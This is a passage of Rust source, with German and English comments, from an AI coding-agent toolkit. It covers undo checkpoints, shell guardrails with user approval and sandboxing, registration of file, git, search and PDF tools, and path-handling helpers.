        // Only the newest entry of a file describes its present state.
        for (position, name, after) in recorded.into_iter().rev() {
            let Ok(path) = self.safe(&name) else {
                continue;
            };
            if !seen.insert(path.clone()) {
                continue;
            }
            if let Some(after) = after.filter(|after| after.matches_file(&path)) {
                files.push((position, path, after));
            }
        }
        Some(NotedFiles {
            epoch,
            end,
            untracked_started,
            files,
        })
    }

    fn record_reworked_files(&self, noted: NotedFiles) {
        for (position, path, before) in noted.files {
            if before.matches_file(&path) {
                continue;
            }
            let Some(now) = Fingerprint::of_file(&path, READ_FILE_MAX_BYTES) else {
                continue;
            };
            let mut stack = self.checkpoints.lock().unwrap();
            // An undo meanwhile: the positions may name other entries.
            if stack.epoch != noted.epoch {
                return;
            }
            // `now` may be the work of a tool that started meanwhile.
            if stack.untracked_started != noted.untracked_started {
                return;
            }
            // Edited again meanwhile: the content belongs to that newer entry.
            let newer = noted.end.saturating_sub(stack.trimmed);
            if stack.entries[newer.min(stack.entries.len())..]
                .iter()
                .any(|cp| self.safe(&cp.pfad).is_ok_and(|p| p == path))
            {
                continue;
            }
            // `None`: trimmed meanwhile.
            if let Some(i) = position.checked_sub(stack.trimmed) {
                let UndoStack { entries, store, .. } = &mut *stack;
                entries[i].nachher = Some(now);
                if let Some(store) = store {
                    store.update(i, &entries[i]);
                }
            }
        }
    }

    /// `Ok` when the file is still as the edit of `cp` left it, or when there
    /// is nothing to compare with. A file that was undone already fails here
    /// too: that is what stops a stale entry (its file could not be deleted)
    /// from undoing a second time.
    fn unchanged_since(&self, cp: &Checkpoint) -> Result<(), String> {
        let Some(erwartet) = cp.nachher else {
            return Ok(());
        };
        if matches!(cp.vorher, Vorzustand::NichtGesichert) {
            return Ok(());
        }
        if self.safe(&cp.pfad).is_ok_and(|p| erwartet.matches_file(&p)) {
            return Ok(());
        }
        Err(format!(
            "{}: changed since this edit, not undone. The entry stays; restore the file \
             by hand, or drop the stored entries with `agentkit checkpoints purge`.",
            cp.pfad
        ))
    }

    /// Guardrails, protected paths and the approval callback for a shell
    /// command. `Some(text)` = refused, `text` is the soft tool result.
    /// Shared by `run_shell` and `shell_start`; `tool` is the one that asks.
    fn shell_vorpruefung(&self, tool: &'static str, command: &str) -> Option<String> {
        // Guardrails BEFORE the approval callback: `-y` lives in the callback,
        // and a block it could lift would be no block. The refusal is a soft
        // result, like a refusal by the human: the model should correct itself,
        // the run should not abort.
        if let Some(regel) = self.guardrails.verbietet(command) {
            return Some(format!(
                "ABGELEHNT durch eine Leitplanke der Projekt-Instruktionen: »{regel}«. \
                 Diese Sperre gilt auch mit --yes — such einen anderen Weg."
            ));
        }
        // Geschützte Pfade gelten auch hier — sonst ist die Sperre in
        // `write_file`/`edit_file` bloß eine Umleitung (siehe
        // `shell_schreibt_geschuetztes`).
        if let Some(pfad) = self.shell_schreibt_geschuetztes(command) {
            return Some(format!(
                "ERROR: Dieses Kommando schreibt auf {pfad}, und dieser Pfad ist in \
diesem Lauf gesperrt — auch über die Shell. Lesen und Ausführen bleibt erlaubt \
(z. B. Tests dort laufen lassen). Ändere den Quellcode, der das gewünschte \
Verhalten herstellt."
            ));
        }
        if self.inner.approval
            && !self.guardrails.allows_for(tool, command)
            && !ApprovalRequest::new(tool, command).ask(&self.inner.approve, command)
        {
            return Some("ABGELEHNT vom Benutzer.".to_string());
        }
        None
    }

    /// With `--sandbox` ([`crate::sandbox`]): the shell child may write only to
    /// the workspace and the added directories, through the handles opened
    /// when they became known. The list is read at every spawn, so a directory
    /// added at runtime counts at once. `Err` when requested but not
    /// enforceable: the command must not run without it.
    ///
    /// The git children that run without approval get the same limit.
    fn sandbox_shell(&self, cmd: &mut Command) -> Result<(), String> {
        if !crate::sandbox::requested() {
            return Ok(());
        }
        let mut writable = vec![self.inner.workspace.clone()];
        writable.extend(self.add_dirs());
        self.sandbox_roots.restrict(cmd, &writable)
    }

    pub fn run_shell(&self, command: &str) -> Result<String, String> {
        if let Some(refused) = self.shell_vorpruefung("run_shell", command) {
            return Ok(refused);
        }
        let mut cmd = shell_command(command);
        cmd.current_dir(&self.inner.workspace);
        self.sandbox_shell(&mut cmd)?;

        // Timeout + Stop-Knopf: der laufende Befehl wird bei Abbruch sofort
        // beendet, statt bis zum Timeout weiterzulaufen.
        let cancel = self.run.cancel();
        match run_with_timeout(cmd, self.inner.shell_timeout, cancel.as_ref()) {
            Ok(RunOutcome::Done(out)) => {
                let stdout = String::from_utf8_lossy(&out.stdout);
                let stderr = String::from_utf8_lossy(&out.stderr);
                let code = out.status.code().unwrap_or(-1);
                let mut hinweise = String::new();
                // Ein Befehl, der den Arbeitsbaum zurücksetzt, wirft die eigene
                // Arbeit weg — das muss im Ergebnis stehen, sonst merkt es niemand.
                if code == 0 && verwirft_aenderungen(command) {
                    hinweise.push_str(VERWORFEN_HINWEIS);
                }
                // Erfolg ohne jede Ausgabe ist zweideutig, und die Zweideutigkeit
                // kostete im Benchmark-Lauf 2026-08-08 Aufgaben: `python3
                // foo_test.py` auf einer Exercism-Testdatei ohne
                // `unittest.main()` führt NICHTS aus, schweigt und liefert
                // exit=0 — der Agent las daraus „Tests grün". Bei einem
                // Testrunner-Kommando ist Schweigen also gerade kein Beweis.
                if code == 0 && stdout.trim().is_empty() && stderr.trim().is_empty() {
                    hinweise.push_str(STUMM_HINWEIS);
                }
                let platz = SHELL_OUTPUT_BUDGET.saturating_sub(hinweise.chars().count());
                let (stdout, stderr) = teile_ausgabe(&stdout, &stderr, platz);
                Ok(format!(
                    "exit={code}\n--- STDOUT ---\n{stdout}\n--- STDERR ---\n{stderr}{hinweise}"
                ))
            }
            Ok(RunOutcome::Timeout) => Ok(format!(
                "ERROR: Timeout nach {}s. Das Limit ist über --shell-timeout SEKUNDEN \
                 konfigurierbar (Default: 120).",
                self.inner.shell_timeout
            )),
            // Weiches Ergebnis: der Loop beendet den Lauf beim nächsten
            // Cancel-Check selbst mit "(abgebrochen)".
            Ok(RunOutcome::Cancelled) => Ok(CANCELLED_RESULT.to_string()),
            Err(e) => Err(e),
        }
    }

    /// Registriert die Coding-Tools in `registry`.
    ///
    /// `only` beschränkt auf die genannten Tool-Namen (z. B. [`READ_ONLY_TOOLS`]
    /// für eine read-only-Sub-Agenten-Rolle); `None` = alle Tools.
    pub fn register(&self, registry: &mut ToolRegistry, only: Option<&[&str]>) {
        registry.workspace_hooks = (!self.hooks.is_empty()).then(|| self.workspace_hooks());
        registry.mcp_restart_approval = self.mcp_restart_approval.clone();
        registry.mcp_result_listener = self.mcp_result_listener.clone();
        let want = |name: &str| only.is_none_or(|o| o.contains(&name));
        let vorher: std::collections::HashSet<String> = registry.names().into_iter().collect();

        if want("list_files") {
            let me = self.clone();
            registry.add(
                "list_files",
                "Listet Dateien in einem Verzeichnis der Sandbox.",
                json!({"type": "object", "properties": {"path": {"type": "string"}}, "required": []}),
                move |args: Value| {
                    let path = args.get("path").and_then(Value::as_str).unwrap_or(".");
                    me.list_files(path)
                },
            );
        }
        if want("glob_files") {
            let me = self.clone();
            registry.add(
                "glob_files",
                "Find files by glob pattern (e.g. '**/*.py'). Inside a Git repository, \
                 files ignored by Git (.gitignore) are skipped. Read-only, no approval.",
                json!({"type": "object", "properties": {
                    "pattern": {"type": "string", "description": "Glob pattern, e.g. '**/*.py' or 'src/*.ts'."},
                    "path": {"type": "string", "description": "Start directory (default '.')."},
                    "include_ignored": {"type": "boolean", "description": "Also list files ignored by Git (default false)."}},
                 "required": ["pattern"]}),
                move |args: Value| {
                    let pattern = args.get("pattern").and_then(Value::as_str).unwrap_or("**/*");
                    let path = args.get("path").and_then(Value::as_str).unwrap_or(".");
                    let include_ignored = args.get("include_ignored").and_then(Value::as_bool);
                    me.glob_files_in(pattern, path, 200, include_ignored.unwrap_or(false))
                },
            );
        }
        if want("grep") {
            let me = self.clone();
            registry.add(
                "grep",
                "Search file contents by regex and return 'path:line: text'. Inside a \
                 Git repository, files ignored by Git (.gitignore) are skipped. Read-only.",
                json!({"type": "object", "properties": {
                    "pattern": {"type": "string", "description": "Regex search pattern."},
                    "path": {"type": "string", "description": "Start directory (default '.')."},
                    "glob": {"type": "string", "description": "Only these files, e.g. '**/*.py'."},
                    "include_ignored": {"type": "boolean", "description": "Also search files ignored by Git (default false)."}},
                 "required": ["pattern"]}),
                with_strings(&["pattern"], move |args: Value| {
                    let pattern = args.get("pattern").and_then(Value::as_str).unwrap_or("");
                    let path = args.get("path").and_then(Value::as_str).unwrap_or(".");
                    let glob = args.get("glob").and_then(Value::as_str).unwrap_or("**/*");
                    let include_ignored = args.get("include_ignored").and_then(Value::as_bool);
                    me.grep_in(pattern, path, glob, 200, include_ignored.unwrap_or(false))
                }),
            );
        }
        if self.repo_map && want("repo_map") {
            let me = self.clone();
            registry.add(
                "repo_map",
                "Outline declarations and Markdown headings by file and line. Read-only, \
                 approximate (line patterns can miss multiline definitions or match comments). \
                 Supports Rust, Python, JS/TS, Go, C# and Java. Narrow by path or symbol name.",
                json!({"type": "object", "properties": {
                    "path": {"type": "string", "description": "Directory (default '.') or single file for a detailed outline."},
                    "query": {"type": "string", "description": "Case-insensitive substring of a symbol name or heading."},
                    "glob": {"type": "string", "description": "Filter paths relative to the start directory, e.g. '**/*.rs'."},
                    "include_ignored": {"type": "boolean", "description": "Also search files ignored by Git (default false)."},
                    "max_chars": {"type": "integer", "minimum": 256, "maximum": 15000, "description": "Output budget in characters (default 8000)."}},
                 "required": []}),
                move |args| me.repo_map(args),
            );
        }
        if want("read_file") {
            let me = self.clone();
            registry.add(
                "read_file",
                "Liest eine Datei aus der Sandbox. Mit 'von'/'bis' nur diesen \
                 Zeilenbereich (1-basiert, 'bis' inklusive) — nutze das für große \
                 Dateien, wenn du die Stelle schon kennst (z. B. aus grep).",
                json!({"type": "object", "properties": {
                    "path": {"type": "string"},
                    "von": {"type": "integer", "description": "Erste Zeile (1-basiert). Ohne 'bis' bis zum Ende."},
                    "bis": {"type": "integer", "description": "Letzte Zeile, inklusive."}},
                 "required": ["path"]}),
                with_strings(&["path"], move |args: Value| {
                    let path = args.get("path").and_then(Value::as_str).unwrap_or("");
                    let zahl = |k: &str| args.get(k).and_then(Value::as_u64).map(|v| v as usize);
                    me.read_file_range(path, zahl("von"), zahl("bis"))
                }),
            );
        }
        #[cfg(feature = "pdf")]
        if want("read_pdf") {
            let me = self.clone();
            registry.add(
                "read_pdf",
                &format!(
                    "Extrahiert den reinen Text aus einer PDF-Datei in der Sandbox (kein OCR). \
                     Für kurze PDFs wie Rechnungen. Ein Ergebnis über {} Zeichen wird in der \
                     Mitte gekürzt — ein großes PDF (Vertrag, Handbuch) zerlegst du \
                     stattdessen mit doc_ingest und liest die Abschnitte einzeln.",
                    crate::memory::TRUNCATE_LIMIT
                ),
                json!({"type": "object", "properties": {"path": {"type": "string"}}, "required": ["path"]}),
                with_strings(&["path"], move |args: Value| {
                    let path = args.get("path").and_then(Value::as_str).unwrap_or("");
                    me.read_pdf(path)
                }),
            );
        }
        if want("doc_ingest") {
            let me = self.clone();
            registry.add(
                "doc_ingest",
                "Zerlegt ein großes Dokument (PDF, Markdown, Text) in Abschnitte und legt sie \
                 als Verzeichnis ab: eine Datei je Abschnitt mit dem Text im Wortlaut, dazu \
                 eine index.md mit der Gliederung. Danach mit read_file und grep darin \
                 arbeiten. Erneut aufrufen ist unschädlich: ist die Quelle unverändert, \
                 geschieht nichts; hat sie sich geändert, wird sie neu zerlegt.",
                json!({"type": "object", "properties": {
                    "path": {"type": "string", "description": "Das Dokument."},
                    "out": {"type": "string", "description": "Zielverzeichnis (Default '.agentkit/docs/<name>')."}},
                 "required": ["path"]}),
                with_strings(&["path"], move |args: Value| {
                    let path = args.get("path").and_then(Value::as_str).unwrap_or("");
                    me.doc_ingest(path, args.get("out").and_then(Value::as_str))
                }),
            );
        }
        if want("git_status") {
            let me = self.clone();
            registry.add(
                "git_status",
                "Zeigt den git-Status (Branch + geänderte Dateien). Read-only. \
                 Liegt das Repo in einem Unterordner, diesen als 'dir' angeben.",
                json!({"type": "object", "properties": {
                    "dir": {"type": "string", "description": "Repo-Unterordner relativ zum Workspace (leer = Workspace)."}},
                 "required": []}),
                move |args: Value| {
                    let dir = args.get("dir").and_then(Value::as_str).unwrap_or("");
                    me.git_status(dir)
                },
            );
        }
        if want("git_diff") {
            let me = self.clone();
            registry.add(
                "git_diff",
                "Zeigt git-Diffs im Workspace: ohne Argumente die unkommittierten Änderungen, \
                 mit 'range' z. B. 'main..HEAD' oder einen Commit. Read-only, keine Rückfrage.",
                json!({"type": "object", "properties": {
                    "range": {"type": "string", "description": "Commit/Range, z. B. 'main..HEAD' (leer = Arbeitskopie)."},
                    "path": {"type": "string", "description": "Auf diese Datei/dieses Verzeichnis beschränken."},
                    "stat": {"type": "boolean", "description": "Nur Übersicht (--stat) statt vollem Patch."},
                    "dir": {"type": "string", "description": "Repo-Unterordner relativ zum Workspace (leer = Workspace)."}},
                 "required": []}),
                move |args: Value| {
                    let range = args.get("range").and_then(Value::as_str).unwrap_or("");
                    let path = args.get("path").and_then(Value::as_str).unwrap_or("");
                    let stat = args.get("stat").and_then(Value::as_bool).unwrap_or(false);
                    let dir = args.get("dir").and_then(Value::as_str).unwrap_or("");
                    me.git_diff(dir, range, path, stat)
                },
            );
        }
        if want("git_log") {
            let me = self.clone();
            registry.add(
                "git_log",
                "Zeigt die git-Historie (--oneline) des Workspace. Read-only.",
                json!({"type": "object", "properties": {
                    "limit": {"type": "integer", "description": "Max. Commits (Default 20)."},
                    "path": {"type": "string", "description": "Nur Commits, die diese Datei berühren."},
                    "dir": {"type": "string", "description": "Repo-Unterordner relativ zum Workspace (leer = Workspace)."}},
                 "required": []}),
                move |args: Value| {
                    let limit = args.get("limit").and_then(Value::as_u64).unwrap_or(20) as usize;
                    let path = args.get("path").and_then(Value::as_str).unwrap_or("");
                    let dir = args.get("dir").and_then(Value::as_str).unwrap_or("");
                    me.git_log(dir, limit, path)
                },
            );
        }
        if want("git_show") {
            let me = self.clone();
            registry.add(
                "git_show",
                "Zeigt einen Commit (Metadaten + Patch), Default HEAD. Read-only.",
                json!({"type": "object", "properties": {
                    "ref": {"type": "string", "description": "Commit-Hash/Ref (Default 'HEAD')."},
                    "dir": {"type": "string", "description": "Repo-Unterordner relativ zum Workspace (leer = Workspace)."}},
                 "required": []}),
                move |args: Value| {
                    let reference = args.get("ref").and_then(Value::as_str).unwrap_or("");
                    let dir = args.get("dir").and_then(Value::as_str).unwrap_or("");
                    me.git_show(dir, reference)
                },
            );
        }
        if want("write_file") {
            let me = self.clone();
            registry.add(
                "write_file",
                "Schreibt Text in eine Datei in der Sandbox.",
                json!({"type": "object", "properties": {
                    "path": {"type": "string"}, "content": {"type": "string"}},
                 "required": ["path", "content"]}),
                with_strings(&["path", "content"], move |args: Value| {
                    let path = args.get("path").and_then(Value::as_str).unwrap_or("");
                    let content = args.get("content").and_then(Value::as_str).unwrap_or("");
                    me.write_file(path, content)
                }),
            );
        }
        if want("edit_file") {
            let me = self.clone();
            registry.add(
                "edit_file",
                "Ersetzt einen eindeutigen Textabschnitt in einer Datei.",
                json!({"type": "object", "properties": {
                    "path": {"type": "string"},
                    "old": {"type": "string", "description": "Zu ersetzender Text (eindeutig)."},
                    "new": {"type": "string", "description": "Neuer Text."},
                    "replace_all": {"type": "boolean", "description": "Replace every occurrence of old instead of requiring it to be unique (default false)."}},
                 "required": ["path", "old", "new"]}),
                with_strings(&["path", "old", "new"], move |args: Value| {
                    let path = args.get("path").and_then(Value::as_str).unwrap_or("");
                    let old = args.get("old").and_then(Value::as_str).unwrap_or("");
                    let new = args.get("new").and_then(Value::as_str).unwrap_or("");
                    let replace_all = args
                        .get("replace_all")
                        .and_then(Value::as_bool)
                        .unwrap_or(false);
                    me.edit_file_replace(path, old, new, replace_all)
                }),
            );
        }
        if want("run_shell") {
            let me = self.clone();
            registry.add(
                "run_shell",
                "Führt einen Shell-Befehl in der Sandbox aus (z. B. 'python ...', 'pytest').",
                json!({"type": "object", "properties": {"command": {"type": "string"}},
                       "required": ["command"]}),
                with_strings(&["command"], move |args: Value| {
                    let command = args.get("command").and_then(Value::as_str).unwrap_or("");
                    me.run_shell(command)
                }),
            );
        }
        if self.background_shells {
            if want("shell_start") {
                let me = self.clone();
                registry.add(
                    "shell_start",
                    "Starts a long-running shell command (dev server, watcher, slow build) in \
                     the background and returns its id at once. Same sandbox and approval as \
                     run_shell. Read its output with shell_output, end it with shell_stop.",
                    json!({"type": "object", "properties": {"command": {"type": "string"}},
                           "required": ["command"]}),
                    with_strings(&["command"], move |args: Value| {
                        let command = args.get("command").and_then(Value::as_str).unwrap_or("");
                        me.shell_start(command)
                    }),
                );
            }
            if want("shell_output") {
                let me = self.clone();
                registry.add(
                    "shell_output",
                    "Shows whether a background shell still runs (or its exit code) and the \
                     output it produced since the last call.",
                    json!({"type": "object", "properties": {"id": {"type": "string"}},
                           "required": ["id"]}),
                    with_strings(&["id"], move |args: Value| {
                        let id = args.get("id").and_then(Value::as_str).unwrap_or("");
                        me.shell_output(id)
                    }),
                );
            }
            if want("shell_stop") {
                let me = self.clone();
                registry.add(
                    "shell_stop",
                    "Stops a background shell together with the processes it started and \
                     returns the rest of its output.",
                    json!({"type": "object", "properties": {"id": {"type": "string"}},
                           "required": ["id"]}),
                    with_strings(&["id"], move |args: Value| {
                        let id = args.get("id").and_then(Value::as_str).unwrap_or("");
                        me.shell_stop(id)
                    }),
                );
            }
        }

        #[cfg(feature = "web")]
        if self.web_fetch && want("web_fetch") {
            let me = self.clone();
            registry.add(
                "web_fetch",
                web::DESCRIPTION,
                json!({"type": "object", "properties": {
                    "url": {"type": "string", "description": "Absolute http:// or https:// URL."}},
                 "required": ["url"]}),
                with_strings(&["url"], move |args: Value| {
                    let url = args.get("url").and_then(Value::as_str).unwrap_or("");
                    me.web_fetch(url)
                }),
            );
        }

        // One set per registration = per agent: see `nested_instructions::Seen`.
        let seen: Option<nested_instructions::Seen> =
            self.nested_instructions.then(Default::default);
        if let Some(seen) = &seen {
            // The note may be gone from the context after a reset, rewind or
            // compaction: show it again then.
            let all = seen.clone();
            registry.on_context_reset(Arc::new(move || {
                if let Ok(mut seen) = all.lock() {
                    seen.clear();
                }
            }));
            // ctxman drops single results on its own: only their notes are gone.
            let some = seen.clone();
            registry.on_carrier_change(Arc::new(move |change| {
                if let Ok(mut seen) = some.lock() {
                    seen.carrier_changed(change);
                }
            }));
        }

        // Only the names THIS call registered: a registry may already carry
        // other tools, and neither the declaration nor the hooks of this
        // instance concern them.
        for name in registry.names() {
            if vorher.contains(&name) {
                continue;
            }
            // Optional tools can be safe for planning without expanding the
            // default tool list of every read-only role.
            let effect = if name == "repo_map" || READ_ONLY_TOOLS.contains(&name.as_str()) {
                ToolEffect::ReadOnly
            } else {
                ToolEffect::Destructive
            };
            registry.declare(&name, effect);
            // Inside the hooks: a pre-hook that blocks the call loads nothing,
            // and a post-hook sees what the model will see.
            if let Some(seen) = &seen {
                let n = name.as_str();
                if nested_instructions::READ_TOOLS.contains(&n)
                    || nested_instructions::WRITE_TOOLS.contains(&n)
                {
                    let (me, seen) = (self.clone(), seen.clone());
                    registry.wrap(&name, |f| nested_instructions::wrap(n, f, me, seen));
                }
            }
            if !self.hooks.is_empty() {
                let (hooks, ws, run) = (&self.hooks, &self.inner.workspace, self.run.clone());
                let observe = self.post_observer();
                // The writing tools record their own changes.
                let recorded = effect == ToolEffect::ReadOnly
                    || nested_instructions::WRITE_TOOLS.contains(&name.as_str());
                if !recorded && hooks.has_post_tool() {
                    registry.wrap(&name, |f| self.untracked_changes()(f));
                }
                registry.wrap(&name, |f| {
                    hooks.wrap_observed(&name, f, ws, run, Some(observe))
                });
            }
        }
    }
}

/// Extrahiert den reinen Text aus einer PDF-Datei (Feature `pdf`). Gemeinsame Basis für
/// das sandboxed `read_pdf`-Tool (Agenten) und das `agentkit read-pdf`-Utility (Pipeline).
/// Leerer Text (z. B. gescanntes Bild-PDF ohne Text-Ebene) ⇒ Hinweistext statt Fehler.
#[cfg(feature = "pdf")]
pub fn extract_pdf_text(path: &Path) -> Result<String, String> {
    match catch_pdf_panic(|| pdf_extract::extract_text(path).map_err(|e| e.to_string())) {
        Ok(text) => {
            let trimmed = text.trim();
            if trimmed.is_empty() {
                Ok(
                    "(kein extrahierbarer Text — vermutlich ein gescanntes Bild-PDF \
                    ohne Text-Ebene; hier ist kein OCR verfügbar.)"
                        .to_string(),
                )
            } else {
                Ok(trimmed.to_string())
            }
        }
        Err(e) => Err(format!("PDF konnte nicht gelesen werden: {e}")),
    }
}

/// `pdf_extract` panics on what it does not support, like an unknown encoding or
/// a missing font. For the caller that is an unreadable file like any other.
#[cfg(feature = "pdf")]
fn catch_pdf_panic<T>(read: impl FnOnce() -> Result<T, String>) -> Result<T, String> {
    std::panic::catch_unwind(std::panic::AssertUnwindSafe(read)).unwrap_or_else(|panic| {
        let reason = panic
            .downcast_ref::<String>()
            .map(String::as_str)
            .or_else(|| panic.downcast_ref::<&str>().copied())
            .unwrap_or("unknown reason");
        Err(format!("damaged or not supported ({reason})"))
    })
}

/// Die Abschnitte eines PDFs (siehe [`crate::documents::split_pdf_lines`]).
/// Ein PDF ohne Text-Ebene ist ein Fehler, kein leeres Dokument.
#[cfg(feature = "pdf")]
fn pdf_sections(path: &Path) -> Result<Vec<crate::documents::Section>, String> {
    let read = || {
        let mut doc = pdf_extract::Document::load(path).map_err(|e| e.to_string())?;
        if doc.is_encrypted() {
            doc.decrypt("").map_err(|e| e.to_string())?;
        }
        let mut zeilen = PdfLines::default();
        pdf_extract::output_doc(&doc, &mut zeilen).map_err(|e| e.to_string())?;
        Ok(zeilen)
    };
    let zeilen =
        catch_pdf_panic(read).map_err(|e| format!("PDF konnte nicht gelesen werden: {e}"))?;
    let sections = crate::documents::split_pdf_lines(&zeilen.lines);
    if sections.is_empty() {
        return Err(
            "kein extrahierbarer Text — vermutlich ein gescanntes Bild-PDF ohne \
             Text-Ebene; hier ist kein OCR verfügbar."
                .to_string(),
        );
    }
    Ok(sections)
}

/// Sammelt den Text eines PDFs zeilenweise, mit Seite und Schriftgröße je
/// Zeile — das, was `pdf_extract::extract_text` verwirft und woran sich eine
/// Überschrift erkennen lässt.
///
/// Wann eine Zeile endet und wo ein Leerzeichen steht, entscheidet dieselbe
/// Regel wie in `pdf_extract::PlainTextOutput` (dort abgeschrieben, weil der
/// Typ seine Zeilen nicht herausgibt): `doc_ingest` und `read_pdf` sollen
/// denselben Text liefern.
#[cfg(feature = "pdf")]
#[derive(Default)]
struct PdfLines {
    lines: Vec<crate::documents::PageLine>,
    page: usize,
    page_height: f64,
    last_end: f64,
    last_y: f64,
    first_char: bool,
    current: String,
    size_sum: f64,
    size_count: usize,
}

#[cfg(feature = "pdf")]
impl PdfLines {
    fn flush_line(&mut self) {
        let size = if self.size_count == 0 {
            0.0
        } else {
            self.size_sum / self.size_count as f64
        };
        self.lines.push(crate::documents::PageLine {
            page: self.page,
            size,
            text: std::mem::take(&mut self.current),
        });
        (self.size_sum, self.size_count) = (0.0, 0);
    }
}

#[cfg(feature = "pdf")]
impl pdf_extract::OutputDev for PdfLines {
    fn begin_page(
        &mut self,
        page_num: u32,
        media_box: &pdf_extract::MediaBox,
        _art_box: Option<(f64, f64, f64, f64)>,
    ) -> Result<(), pdf_extract::OutputError> {
        self.page = page_num as usize;
        self.page_height = media_box.ury - media_box.lly;
        // Wie ein frischer `PlainTextOutput` je Seite: das erste Zeichen
        // beginnt keine neue Zeile gegenüber der Seite davor.
        (self.last_end, self.last_y, self.first_char) = (100_000.0, 0.0, false);
        Ok(())
    }

    fn end_page(&mut self) -> Result<(), pdf_extract::OutputError> {
        // Keine Zeile läuft über einen Seitenumbruch.
        self.flush_line();
        Ok(())
    }

    fn output_character(
        &mut self,
        trm: &pdf_extract::Transform,
        width: f64,
        _spacing: f64,
        font_size: f64,
        char: &str,
    ) -> Result<(), pdf_extract::OutputError> {
        // Position im gespiegelten Seitenkoordinatensystem (y wächst nach
        // unten) und die Seitenlänge des Quadrats mit der Fläche des
        // transformierten Schriftgrads — beides wie in `PlainTextOutput`.
        let (x, y) = (trm.m31, self.page_height - trm.m32);
        let size = ((font_size * (trm.m11 + trm.m21)) * (font_size * (trm.m12 + trm.m22)))
            .abs()
            .sqrt();
        if self.first_char {
            if (y - self.last_y).abs() > size * 1.5 {
                self.flush_line();
            }
            if x < self.last_end && (y - self.last_y).abs() > size * 0.5 {
                self.flush_line();
            }
            if x > self.last_end + size * 0.1 {
                self.current.push(' ');
            }
        }
        self.current.push_str(char);
        if !char.trim().is_empty() {
            self.size_sum += size;
            self.size_count += 1;
        }
        self.first_char = false;
        self.last_y = y;
        self.last_end = x + width * size;
        Ok(())
    }

    fn begin_word(&mut self) -> Result<(), pdf_extract::OutputError> {
        self.first_char = true;
        Ok(())
    }

    fn end_word(&mut self) -> Result<(), pdf_extract::OutputError> {
        Ok(())
    }

    fn end_line(&mut self) -> Result<(), pdf_extract::OutputError> {
        Ok(())
    }
}

#[cfg(not(feature = "pdf"))]
fn pdf_sections(_path: &Path) -> Result<Vec<crate::documents::Section>, String> {
    Err("dieses Build liest keine PDFs (Feature `pdf` fehlt).".to_string())
}

fn default_approve(command: &str) -> bool {
    // Lock before displaying the command. Locking only for read_line lets
    // another parallel tool print its prompt and consume this answer.
    prompt_shell(command, std::io::stdin().lock())
}

fn prompt_shell(command: &str, mut input: impl std::io::BufRead) -> bool {
    use std::io::{self, Write};
    let shown = crate::visible_text(command);
    print!("\n⚠️  Run shell command?\n  {shown}\n[y/N] ");
    io::stdout().flush().ok();
    let mut ans = String::new();
    if input.read_line(&mut ans).is_err() {
        return false;
    }
    matches!(ans.trim().to_lowercase().as_str(), "j" | "ja" | "y" | "yes")
}

/// Liegt der (bereits [`normalize`]-lexikalisch aufgelöste) Pfad `resolved`
/// unter `wurzel`? Es zählt der REALE Ort ([`real_ancestor`]; `starts_with` ist
/// bei Gleichheit wahr — die Wurzel selbst ist erlaubt): ein Symlink im Baum,
/// der nach außen zeigt, rutscht so nicht durch, und umgekehrt gilt ein Pfad,
/// der die (kanonisierte) Wurzel über einen Link erreicht, nicht als fremd.
/// Nur ohne auflösbaren Vorfahren (`None`) entscheidet die lexikalische
/// Prüfung. Gemeinsamer Kern von [`CodingTools::safe`] und
/// [`CodingTools::safe_read`], die je eine bzw. mehrere Wurzeln damit prüfen.
fn unter_wurzel(resolved: &Path, wurzel: &Path) -> bool {
    match real_ancestor(resolved) {
        Ok(Some(real)) => real.starts_with(wurzel),
        Ok(None) => resolved.starts_with(wurzel),
        Err(_) => false,
    }
}

/// Löst ein führendes `~` gegen das Home-Verzeichnis auf (`HOME`, unter
/// Windows `USERPROFILE`); alles andere bleibt, wie es ist.
fn tilde_aufgeloest(path: &str) -> PathBuf {
    let rest = match path.strip_prefix('~') {
        Some(rest) if rest.is_empty() || rest.starts_with(['/', '\\']) => rest,
        _ => return PathBuf::from(path),
    };
    match std::env::var_os("HOME").or_else(|| std::env::var_os("USERPROFILE")) {
        Some(home) => PathBuf::from(home).join(rest.trim_start_matches(['/', '\\'])),
        None => PathBuf::from(path),
    }
}

/// Does the file system of `path` ignore the case of names? Asked of the last
/// part of the path with ASCII letters: the same file must answer to the name
/// in the opposite case. `false` if that part does not exist.
#[cfg(unix)]
fn names_ignore_case(path: &Path) -> bool {
    use std::os::unix::fs::MetadataExt;
    let swap = |c: char| {
        if c.is_ascii_lowercase() {
            c.to_ascii_uppercase()
        } else {
            c.to_ascii_lowercase()
        }
    };
    let id = |p: &Path| std::fs::metadata(p).ok().map(|m| (m.dev(), m.ino()));
    path.ancestors()
        .find_map(|p| {
            let name = p.file_name()?.to_str()?;
            let other: String = name.chars().map(swap).collect();
            (other != name)
                .then(|| p.with_file_name(other))
                .map(|other| id(p).is_some_and(|this| id(&other) == Some(this)))
        })
        .unwrap_or(false)
}

/// Elsewhere [`fold_case`] ignores the case already.
#[cfg(not(unix))]
fn names_ignore_case(_: &Path) -> bool {
    false
}

/// [`Path::canonicalize`], aber ohne Windows' `\\?\`-Erweiterte-Längen-Präfix.
///
/// Ohne das Strippen zählen zwei Schreibweisen desselben Ortes als
/// „verschieden": Eine `read_root` wird in [`CodingTools::with_read_roots`]
/// kanonisiert und bekommt dadurch unter Windows den Präfix, ein vom Modell
/// übergebener absoluter Pfad (`C:\…`) nie — der lexikalische `starts_with`
/// in [`unter_wurzel`] schlüge sonst fehl, obwohl beide Pfade denselben Ort
/// meinen. Unter Unix ein No-op (kein solcher Präfix).
///
/// Öffentlich, weil ein Frontend dieselbe Schreibweise braucht, wenn es selbst
/// entscheidet, ob ein Verzeichnis unter einer Wurzel liegt (ACP über TCP).
pub fn kanonisch(path: &Path) -> Option<PathBuf> {
    let real = path.canonicalize().ok()?;
    #[cfg(windows)]
    {
        if let Some(kurz) = ohne_verbatim(&real.to_string_lossy()) {
            return Some(PathBuf::from(kurz));
        }
    }
    Some(real)
}

/// Die gewöhnliche Schreibweise eines `\\?\`-Pfades, `None` ohne den Präfix.
///
/// Eine Netzfreigabe kommt als `\\?\UNC\server\share` zurück; nur `\\?\`
/// abzuschneiden ließe das relative `UNC\server\share` übrig.
#[cfg_attr(not(windows), allow(dead_code))]
fn ohne_verbatim(pfad: &str) -> Option<String> {
    if let Some(rest) = pfad.strip_prefix(r"\\?\UNC\") {
        return Some(format!(r"\\{rest}"));
    }
    pfad.strip_prefix(r"\\?\").map(str::to_string)
}

/// Absolute, normalized form of `path` that does not change when the path
/// comes into existence: canonical (without the `\\?\` prefix) as far as it
/// exists, the missing rest appended. For identities kept on disk (session
/// keys, workspace bindings), where two spellings of one place must agree.
